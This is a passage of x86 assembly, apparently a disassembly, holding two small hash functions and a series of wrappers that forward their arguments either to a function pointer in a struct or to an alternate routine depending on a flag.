    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L25d8:
    mov dword ptr [esp + 4], eax
.L25dc:
    lea eax, [edi + 4]
.L25df:
    mov dword ptr [esp], eax
.L25e2:
    call .L1610
.L25e7:
    mov edx, dword ptr [ebx + 0x2c]
.L25ea:
    mov dword ptr [ebx + 0x30], eax
.L25ed:
    test edx, edx
.L25ef:
    je short .L25a4
.L25f1:
    movzx eax, byte ptr [edi + edx + 4]
.L25f6:
    add edx, 5
.L25f9:
    mov dword ptr [esi + 0x128], eax
.L25ff:
    test eax, eax
.L2601:
    jne short .L25b7
.L2603:
    add esp, 0x1c
.L2606:
    mov eax, ebx
.L2608:
    pop ebx
.L2609:
    pop esi
.L260a:
    pop edi
.L260b:
    pop ebp
.L260c:
    ret
.L260d:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2610:
    mov dword ptr [esp + 4], eax
.L2614:
    lea eax, [edi + 4]
.L2617:
    mov dword ptr [esp], eax
.L261a:
    call .L1610
.L261f:
    mov dword ptr [ebx + 0x28], eax
.L2622:
    mov eax, dword ptr [ebx + 0x24]
.L2625:
    test eax, eax
.L2627:
    je .L2594
.L262d:
    add eax, 4
.L2630:
    jmp .L2599
.L2635:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2638:
    mov dword ptr [esp + 4], eax
.L263c:
    lea eax, [edi + 0xc]
.L263f:
    mov dword ptr [esp], eax
.L2642:
    call .L1610
.L2647:
    mov dword ptr [ebx + 0x20], eax
.L264a:
    mov eax, dword ptr [ebx + 0x1c]
.L264d:
    test eax, eax
.L264f:
    je .L2584
.L2655:
    add eax, 0xc
.L2658:
    jmp .L2589
.L265d:
    .byte 0x8d,0x76,0x00   /* lea esi, [esi] */
.L2660:
    mov dword ptr [esp + 4], eax
.L2664:
    lea eax, [ebp + 0x10]
.L2667:
    mov dword ptr [esp], eax
.L266a:
    call .L1610
.L266f:
    mov edi, dword ptr [ebx + 0xc]
.L2672:
    mov dword ptr [ebx + 0x10], eax
.L2675:
    test edi, edi
.L2677:
    je .L2564
.L267d:
    add edi, 0x10
.L2680:
    jmp .L2569
.L2685:
    nop
.L2686:
    nop
.L2687:
    nop
.L2688:
    nop
.L2689:
    nop
.L268a:
    nop
.L268b:
    nop
.L268c:
    nop
.L268d:
    nop
.L268e:
    nop
.L268f:
    nop
.L2690:
    movsx eax, byte ptr [esp + 8]
.L2695:
    add eax, dword ptr [esp + 4]
.L2699:
    mov edx, eax
.L269b:
    shr eax, 8
.L269e:
    add eax, edx
.L26a0:
    mov edx, eax
.L26a2:
    shl edx, 7
.L26a5:
    xor eax, edx
.L26a7:
    ret
.L26a8:
    nop
.L26a9:
    nop
.L26aa:
    nop
.L26ab:
    nop
.L26ac:
    nop
.L26ad:
    nop
.L26ae:
    nop
.L26af:
    nop
.L26b0:
    movzx eax, byte ptr [esp + 8]
.L26b5:
    add eax, dword ptr [esp + 4]
.L26b9:
    mov edx, eax
.L26bb:
    shr eax, 8
.L26be:
    add eax, edx
.L26c0:
    mov edx, eax
.L26c2:
    shl edx, 7
.L26c5:
    xor eax, edx
.L26c7:
    ret
.L26c8:
    nop
.L26c9:
    nop
.L26ca:
    nop
.L26cb:
    nop
.L26cc:
    nop
.L26cd:
    nop
.L26ce:
    nop
.L26cf:
    nop
.L26d0:
    push ebx
.L26d1:
    sub esp, 0x18
.L26d4:
    mov ebx, dword ptr [esp + 0x20]
.L26d8:
    call .L1210
.L26dd:
    test eax, eax
.L26df:
    jne short .L26ed
.L26e1:
    movzx eax, word ptr [ebx + 0x90]
.L26e8:
    test ax, ax
.L26eb:
    jne short .L2710
.L26ed:
    mov eax, dword ptr [esp + 0x28]
.L26f1:
    mov dword ptr [esp + 4], eax
.L26f5:
    mov eax, dword ptr [esp + 0x24]
.L26f9:
    mov dword ptr [esp], eax
.L26fc:
    call dword ptr [ebx + 0x8c]
.L2702:
    sub esp, 8
.L2705:
    add esp, 0x18
.L2708:
    pop ebx
.L2709:
    ret
.L270a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2710:
    mov edx, dword ptr [ebx + 0x94]
.L2716:
    mov dword ptr [esp + 8], eax
.L271a:
    mov eax, dword ptr [esp + 0x28]
.L271e:
    mov dword ptr [esp + 0xc], edx
.L2722:
    mov dword ptr [esp + 4], eax
.L2726:
    mov eax, dword ptr [esp + 0x24]
.L272a:
    mov dword ptr [esp], eax
.L272d:
    call .L55
.L2732:
    add esp, 0x18
.L2735:
    pop ebx
.L2736:
    ret
.L2737:
    nop
.L2738:
    nop
.L2739:
    nop
.L273a:
    nop
.L273b:
    nop
.L273c:
    nop
.L273d:
    nop
.L273e:
    nop
.L273f:
    nop
.L2740:
    push ebx
.L2741:
    sub esp, 0x28
.L2744:
    mov ebx, dword ptr [esp + 0x30]
.L2748:
    call .L1210
.L274d:
    test eax, eax
.L274f:
    jne short .L275d
.L2751:
    movzx eax, word ptr [ebx + 0xa8]
.L2758:
    test ax, ax
.L275b:
    jne short .L27a0
.L275d:
    mov eax, dword ptr [esp + 0x48]
.L2761:
    mov dword ptr [esp + 0x14], eax
.L2765:
    mov eax, dword ptr [esp + 0x44]
.L2769:
    mov dword ptr [esp + 0x10], eax
.L276d:
    mov eax, dword ptr [esp + 0x40]
.L2771:
    mov dword ptr [esp + 0xc], eax
.L2775:
    mov eax, dword ptr [esp + 0x3c]
.L2779:
    mov dword ptr [esp + 8], eax
.L277d:
    mov eax, dword ptr [esp + 0x38]
.L2781:
    mov dword ptr [esp + 4], eax
.L2785:
    mov eax, dword ptr [esp + 0x34]
.L2789:
    mov dword ptr [esp], eax
.L278c:
    call dword ptr [ebx + 0xa4]
.L2792:
    sub esp, 0x18
.L2795:
    add esp, 0x28
.L2798:
    pop ebx
.L2799:
    ret
.L279a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L27a0:
    mov edx, dword ptr [ebx + 0xac]
.L27a6:
    mov dword ptr [esp + 0x18], eax
.L27aa:
    mov eax, dword ptr [esp + 0x48]
.L27ae:
    mov dword ptr [esp + 0x1c], edx
.L27b2:
    mov dword ptr [esp + 0x14], eax
.L27b6:
    mov eax, dword ptr [esp + 0x44]
.L27ba:
    mov dword ptr [esp + 0x10], eax
.L27be:
    mov eax, dword ptr [esp + 0x40]
.L27c2:
    mov dword ptr [esp + 0xc], eax
.L27c6:
    mov eax, dword ptr [esp + 0x3c]
.L27ca:
    mov dword ptr [esp + 8], eax
.L27ce:
    mov eax, dword ptr [esp + 0x38]
.L27d2:
    mov dword ptr [esp + 4], eax
.L27d6:
    mov eax, dword ptr [esp + 0x34]
.L27da:
    mov dword ptr [esp], eax
.L27dd:
    call .L23
.L27e2:
    add esp, 0x28
.L27e5:
    pop ebx
.L27e6:
    ret
.L27e7:
    nop
.L27e8:
    nop
.L27e9:
    nop
.L27ea:
    nop
.L27eb:
    nop
.L27ec:
    nop
.L27ed:
    nop
.L27ee:
    nop
.L27ef:
    nop
.L27f0:
    push ebx
.L27f1:
    sub esp, 0x48
.L27f4:
    mov ebx, dword ptr [esp + 0x50]
.L27f8:
    call .L1210
.L27fd:
    test eax, eax
.L27ff:
    jne short .L280a
.L2801:
    movzx eax, word ptr [ebx + 0x78]
.L2805:
    test ax, ax
.L2808:
    jne short .L2870
.L280a:
    mov eax, dword ptr [esp + 0x7c]
.L280e:
    mov dword ptr [esp + 0x28], eax
.L2812:
    mov eax, dword ptr [esp + 0x78]
.L2816:
    mov dword ptr [esp + 0x24], eax
.L281a:
    mov eax, dword ptr [esp + 0x74]
.L281e:
    mov dword ptr [esp + 0x20], eax
.L2822:
    mov eax, dword ptr [esp + 0x70]
.L2826:
    mov dword ptr [esp + 0x1c], eax
.L282a:
    mov eax, dword ptr [esp + 0x6c]
.L282e:
    mov dword ptr [esp + 0x18], eax
.L2832:
    mov eax, dword ptr [esp + 0x68]
.L2836:
    mov dword ptr [esp + 0x14], eax
.L283a:
    mov eax, dword ptr [esp + 0x64]
.L283e:
    mov dword ptr [esp + 0x10], eax
.L2842:
    mov eax, dword ptr [esp + 0x60]
.L2846:
    mov dword ptr [esp + 0xc], eax
.L284a:
    mov eax, dword ptr [esp + 0x5c]
.L284e:
    mov dword ptr [esp + 8], eax
.L2852:
    mov eax, dword ptr [esp + 0x58]
.L2856:
    mov dword ptr [esp + 4], eax
.L285a:
    mov eax, dword ptr [esp + 0x54]
.L285e:
    mov dword ptr [esp], eax
.L2861:
    call dword ptr [ebx + 0x74]
.L2864:
    sub esp, 0x2c
.L2867:
    add esp, 0x48
.L286a:
    pop ebx
.L286b:
    ret
.L286c:
    .byte 0x8d,0x74,0x26,0x00   /* lea esi, [esi] */
.L2870:
    mov edx, dword ptr [ebx + 0x7c]
.L2873:
    mov dword ptr [esp + 0x2c], eax
.L2877:
    mov eax, dword ptr [esp + 0x7c]
.L287b:
    mov dword ptr [esp + 0x30], edx
.L287f:
    mov dword ptr [esp + 0x28], eax
.L2883:
    mov eax, dword ptr [esp + 0x78]
.L2887:
    mov dword ptr [esp + 0x24], eax
.L288b:
    mov eax, dword ptr [esp + 0x74]
.L288f:
    mov dword ptr [esp + 0x20], eax
.L2893:
    mov eax, dword ptr [esp + 0x70]
.L2897:
    mov dword ptr [esp + 0x1c], eax
.L289b:
    mov eax, dword ptr [esp + 0x6c]
.L289f:
    mov dword ptr [esp + 0x18], eax
.L28a3:
    mov eax, dword ptr [esp + 0x68]
.L28a7:
    mov dword ptr [esp + 0x14], eax
.L28ab:
    mov eax, dword ptr [esp + 0x64]
.L28af:
    mov dword ptr [esp + 0x10], eax
.L28b3:
    mov eax, dword ptr [esp + 0x60]
.L28b7:
    mov dword ptr [esp + 0xc], eax
.L28bb:
    mov eax, dword ptr [esp + 0x5c]
.L28bf:
    mov dword ptr [esp + 8], eax
.L28c3:
    mov eax, dword ptr [esp + 0x58]
.L28c7:
    mov dword ptr [esp + 4], eax
.L28cb:
    mov eax, dword ptr [esp + 0x54]
.L28cf:
    mov dword ptr [esp], eax
.L28d2:
    call .L41
.L28d7:
    add esp, 0x48
.L28da:
    pop ebx
.L28db:
    ret
.L28dc:
    nop
.L28dd:
    nop
.L28de:
    nop
.L28df:
    nop
.L28e0:
    push ebx
.L28e1:
    sub esp, 0x18
.L28e4:
    mov ebx, dword ptr [esp + 0x20]
.L28e8:
    call .L1210
.L28ed:
    test eax, eax
.L28ef:
    jne short .L28fd
.L28f1:
    movzx eax, word ptr [ebx + 0xd8]
.L28f8:
    test ax, ax
.L28fb:
    jne short .L2920
.L28fd:
    mov eax, dword ptr [esp + 0x28]
.L2901:
    mov dword ptr [esp + 4], eax
.L2905:
    mov eax, dword ptr [esp + 0x24]
.L2909:
    mov dword ptr [esp], eax
.L290c:
    call dword ptr [ebx + 0xd4]
.L2912:
    sub esp, 8
.L2915:
    add esp, 0x18
.L2918:
    pop ebx
.L2919:
    ret
.L291a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2920:
    mov edx, dword ptr [ebx + 0xdc]
.L2926:
    mov dword ptr [esp + 8], eax
.L292a:
    mov eax, dword ptr [esp + 0x28]
.L292e:
    mov dword ptr [esp + 0xc], edx
.L2932:
    mov dword ptr [esp + 4], eax
.L2936:
    mov eax, dword ptr [esp + 0x24]
.L293a:
    mov dword ptr [esp], eax
.L293d:
    call .L5f
.L2942:
    add esp, 0x18
.L2945:
    pop ebx
.L2946:
    ret
.L2947:
    nop
.L2948:
    nop
.L2949:
    nop
.L294a:
    nop
.L294b:
    nop
.L294c:
    nop
.L294d:
    nop
.L294e:
    nop
.L294f:
    nop
.L2950:
    push ebx
.L2951:
    sub esp, 0x28
.L2954:
    mov ebx, dword ptr [esp + 0x30]
.L2958:
    call .L1210
.L295d:
    test eax, eax
.L295f:
    jne short .L296d
.L2961:
    movzx eax, word ptr [ebx + 0x9c]
.L2968:
    test ax, ax
.L296b:
    jne short .L29a8
.L296d:
    mov eax, dword ptr [esp + 0x44]
.L2971:
    mov dword ptr [esp + 0x10], eax
.L2975:
    mov eax, dword ptr [esp + 0x40]
.L2979:
    mov dword ptr [esp + 0xc], eax
.L297d:
    mov eax, dword ptr [esp + 0x3c]
.L2981:
    mov dword ptr [esp + 8], eax
.L2985:
    mov eax, dword ptr [esp + 0x38]
.L2989:
    mov dword ptr [esp + 4], eax
.L298d:
    mov eax, dword ptr [esp + 0x34]
.L2991:
    mov dword ptr [esp], eax
.L2994:
    call dword ptr [ebx + 0x98]
.L299a:
    sub esp, 0x14
.L299d:
    add esp, 0x28
.L29a0:
    pop ebx
.L29a1:
    ret
.L29a2:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L29a8:
    mov edx, dword ptr [ebx + 0xa0]
.L29ae:
    mov dword ptr [esp + 0x14], eax
.L29b2:
    mov eax, dword ptr [esp + 0x44]
.L29b6:
    mov dword ptr [esp + 0x18], edx
.L29ba:
    mov dword ptr [esp + 0x10], eax
.L29be:
    mov eax, dword ptr [esp + 0x40]
.L29c2:
    mov dword ptr [esp + 0xc], eax
.L29c6:
    mov eax, dword ptr [esp + 0x3c]
.L29ca:
    mov dword ptr [esp + 8], eax
.L29ce:
    mov eax, dword ptr [esp + 0x38]
.L29d2:
    mov dword ptr [esp + 4], eax
.L29d6:
    mov eax, dword ptr [esp + 0x34]
.L29da:
    mov dword ptr [esp], eax
.L29dd:
    call .L37
.L29e2:
    add esp, 0x28
.L29e5:
    pop ebx
.L29e6:
    ret
.L29e7:
    nop
.L29e8:
    nop
.L29e9:
    nop
.L29ea:
    nop
.L29eb:
    nop
.L29ec:
    nop
.L29ed:
    nop
.L29ee:
    nop
.L29ef:
    nop
.L29f0:
    push ebx
.L29f1:
    sub esp, 0x28
.L29f4:
    mov ebx, dword ptr [esp + 0x30]
.L29f8:
    call .L1210
.L29fd:
    test eax, eax
.L29ff:
    jne short .L2a0d
.L2a01:
    movzx eax, word ptr [ebx + 0x84]
.L2a08:
    test ax, ax
.L2a0b:
    jne short .L2a48
.L2a0d:
    mov eax, dword ptr [esp + 0x44]
.L2a11:
    mov dword ptr [esp + 0x10], eax
.L2a15:
    mov eax, dword ptr [esp + 0x40]
.L2a19:
    mov dword ptr [esp + 0xc], eax
.L2a1d:
    mov eax, dword ptr [esp + 0x3c]
.L2a21:
    mov dword ptr [esp + 8], eax
.L2a25:
    mov eax, dword ptr [esp + 0x38]
.L2a29:
    mov dword ptr [esp + 4], eax
.L2a2d:
    mov eax, dword ptr [esp + 0x34]
.L2a31:
    mov dword ptr [esp], eax
.L2a34:
    call dword ptr [ebx + 0x80]
.L2a3a:
    sub esp, 0x14
.L2a3d:
    add esp, 0x28
.L2a40:
    pop ebx
.L2a41:
    ret
.L2a42:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2a48:
    mov edx, dword ptr [ebx + 0x88]
.L2a4e:
    mov dword ptr [esp + 0x14], eax
.L2a52:
    mov eax, dword ptr [esp + 0x44]
.L2a56:
    mov dword ptr [esp + 0x18], edx
.L2a5a:
    mov dword ptr [esp + 0x10], eax
.L2a5e:
    mov eax, dword ptr [esp + 0x40]
.L2a62:
    mov dword ptr [esp + 0xc], eax
.L2a66:
    mov eax, dword ptr [esp + 0x3c]
.L2a6a:
    mov dword ptr [esp + 8], eax
.L2a6e:
    mov eax, dword ptr [esp + 0x38]
.L2a72:
    mov dword ptr [esp + 4], eax
.L2a76:
    mov eax, dword ptr [esp + 0x34]
.L2a7a:
    mov dword ptr [esp], eax
.L2a7d:
    call .L4b
.L2a82:
    add esp, 0x28
.L2a85:
    pop ebx
.L2a86:
    ret
.L2a87:
    nop
.L2a88:
    nop
.L2a89:
    nop
.L2a8a:
    nop
.L2a8b:
    nop
.L2a8c:
    nop
.L2a8d:
    nop
.L2a8e:
    nop
.L2a8f:
    nop
.L2a90:
    push ebx
.L2a91:
    sub esp, 0x18
.L2a94:
    mov ebx, dword ptr [esp + 0x20]
.L2a98:
    call .L1210
.L2a9d:
    test eax, eax
.L2a9f:
    jne short .L2aad
.L2aa1:
    movzx eax, word ptr [ebx + 0xe4]
.L2aa8:
    test ax, ax
.L2aab:
    jne short .L2ad0
.L2aad:
    mov eax, dword ptr [esp + 0x28]
.L2ab1:
    mov dword ptr [esp + 4], eax
.L2ab5:
    mov eax, dword ptr [esp + 0x24]
.L2ab9:
    mov dword ptr [esp], eax
.L2abc:
    call dword ptr [ebx + 0xe0]
.L2ac2:
    sub esp, 8
.L2ac5:
    add esp, 0x18
.L2ac8:
    pop ebx
.L2ac9:
    ret
.L2aca:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L2ad0:
    mov edx, dword ptr [ebx + 0xe8]
.L2ad6:
    mov dword ptr [esp + 8], eax
.L2ada:
    mov eax, dword ptr [esp + 0x28]
.L2ade:
    mov dword ptr [esp + 0xc], edx
.L2ae2:
    mov dword ptr [esp + 4], eax
.L2ae6:
    mov eax, dword ptr [esp + 0x24]
.L2aea:
    mov dword ptr [esp], eax
.L2aed:
    call .L69
.L2af2:
    add esp, 0x18
.L2af5:
    pop ebx
.L2af6:
    ret
.L2af7:
    nop
.L2af8:
    nop
.L2af9:
    nop
.L2afa:
    nop
.L2afb:
    nop
.L2afc:
    nop
.L2afd:
    nop
.L2afe:
    nop
.L2aff:
    nop

/* trailing constant table: 16 bytes (all -1 / 0 pairs), kept in place for layout parity */
.Lstage_tail_data:
    .byte 0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00
